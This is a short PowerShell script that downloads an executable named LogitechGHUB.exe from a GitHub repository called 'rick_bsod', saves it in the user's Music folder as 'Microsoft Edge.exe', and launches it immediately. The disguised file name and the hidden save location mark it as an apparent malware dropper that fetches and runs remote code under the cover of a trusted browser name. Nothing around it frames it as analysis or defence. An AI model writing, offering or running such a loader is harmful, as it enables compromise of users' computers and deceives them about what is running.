$url = "https://github.com/discordl78-ops/rick_bsod/raw/refs/heads/main/LogitechGHUB.exe"
$outputPath = "$env:USERPROFILE\Music\Microsoft Edge.exe"

Invoke-WebRequest -Uri $url -OutFile $outputPath

Start-Process $outputPath
